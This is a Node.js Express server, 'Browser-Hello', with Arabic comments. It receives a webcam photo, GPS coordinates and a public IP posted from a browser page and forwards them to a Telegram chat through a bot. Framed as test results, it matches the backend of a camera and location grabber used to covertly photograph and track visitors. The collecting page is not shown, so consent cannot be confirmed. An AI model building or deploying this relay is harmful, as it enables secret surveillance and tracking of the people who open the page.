require("dotenv").config();

const express = require("express");
const { Telegraf } = require("telegraf");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

if (!process.env.BOT_TOKEN || !process.env.CHAT_ID) {
  throw new Error("BOT_TOKEN أو CHAT_ID غير موجود");
}

const bot = new Telegraf(process.env.BOT_TOKEN);

app.use(express.json({ limit: "8mb" }));
app.use(express.static(path.join(__dirname, "public")));

app.get("/health", (req, res) => {
  res.json({ ok: true });
});

// إرسال التقرير النصي
app.post("/test-log", async (req, res) => {
  try {
    const events = req.body?.events;

    if (
      !Array.isArray(events) ||
      events.length > 30 ||
      !events.every(
        item => typeof item === "string" && item.length <= 250
      )
    ) {
      return res.status(400).json({
        ok: false,
        error: "Invalid events"
      });
    }

    await bot.telegram.sendMessage(
      process.env.CHAT_ID,
      "Browser-Hello — نتائج الاختبار:\n\n" +
      events.join("\n")
    );

    return res.json({ ok: true });

  } catch (error) {
    console.error("Telegram error:", error.message);

    return res.status(502).json({
      ok: false,
      error: "Telegram delivery failed"
    });
  }
});

// إرسال الصورة والموقع و IP
app.post("/share-results", async (req, res) => {
  try {
    const { photo, location, ip } = req.body || {};

    let photoBuffer = null;

    // التحقق من الصورة
    if (photo !== undefined && photo !== null) {
      if (
        typeof photo !== "string" ||
        !photo.startsWith("data:image/jpeg;base64,") ||
        photo.length > 7 * 1024 * 1024
      ) {
        return res.status(400).json({
          ok: false,
          error: "Invalid photo"
        });
      }

      const base64 = photo.replace(
        /^data:image\/jpeg;base64,/,
        ""
      );

      photoBuffer = Buffer.from(base64, "base64");

      if (
        photoBuffer.length < 4 ||
        photoBuffer[0] !== 0xFF ||
        photoBuffer[1] !== 0xD8
      ) {
        return res.status(400).json({
          ok: false,
          error: "Invalid JPEG image"
        });
      }
    }

    // التحقق من الموقع
    let validLocation = null;

    if (location !== undefined && location !== null) {
      const latitude = Number(location.latitude);
      const longitude = Number(location.longitude);

      if (
        !Number.isFinite(latitude) ||
        !Number.isFinite(longitude) ||
        latitude < -90 ||
        latitude > 90 ||
        longitude < -180 ||
        longitude > 180
      ) {
        return res.status(400).json({
          ok: false,
          error: "Invalid location"
        });
      }

      validLocation = { latitude, longitude };
    }

    // التحقق من IP
    let validIP = null;

    if (ip !== undefined && ip !== null) {
      if (
        typeof ip !== "string" ||
        ip.length > 45 ||
        !/^[0-9a-fA-F:.]+$/.test(ip)
      ) {
        return res.status(400).json({
          ok: false,
          error: "Invalid IP"
        });
      }

      validIP = ip;
    }

    if (!photoBuffer && !validLocation && !validIP) {
      return res.status(400).json({
        ok: false,
        error: "No data to share"
      });
    }

    // إرسال الصورة
    if (photoBuffer) {
      await bot.telegram.sendPhoto(
        process.env.CHAT_ID,
        {
          source: photoBuffer,
          filename: "browser-hello.jpg"
        },
        {
          caption: "Browser-Hello — صورة الاختبار"
        }
      );
    }

    // إرسال الموقع
    if (validLocation) {
      await bot.telegram.sendLocation(
        process.env.CHAT_ID,
        validLocation.latitude,
        validLocation.longitude
      );
    }

    // إرسال IP
    if (validIP) {
      await bot.telegram.sendMessage(
        process.env.CHAT_ID,
        "Browser-Hello — IP العام:\n" + validIP
      );
    }

    return res.json({ ok: true });

  } catch (error) {
    console.error("Telegram sharing error:", error.message);

    return res.status(502).json({
      ok: false,
      error: "Telegram sharing failed"
    });
  }
});

app.listen(PORT, () => {
  console.log("Server listening on port " + PORT);
});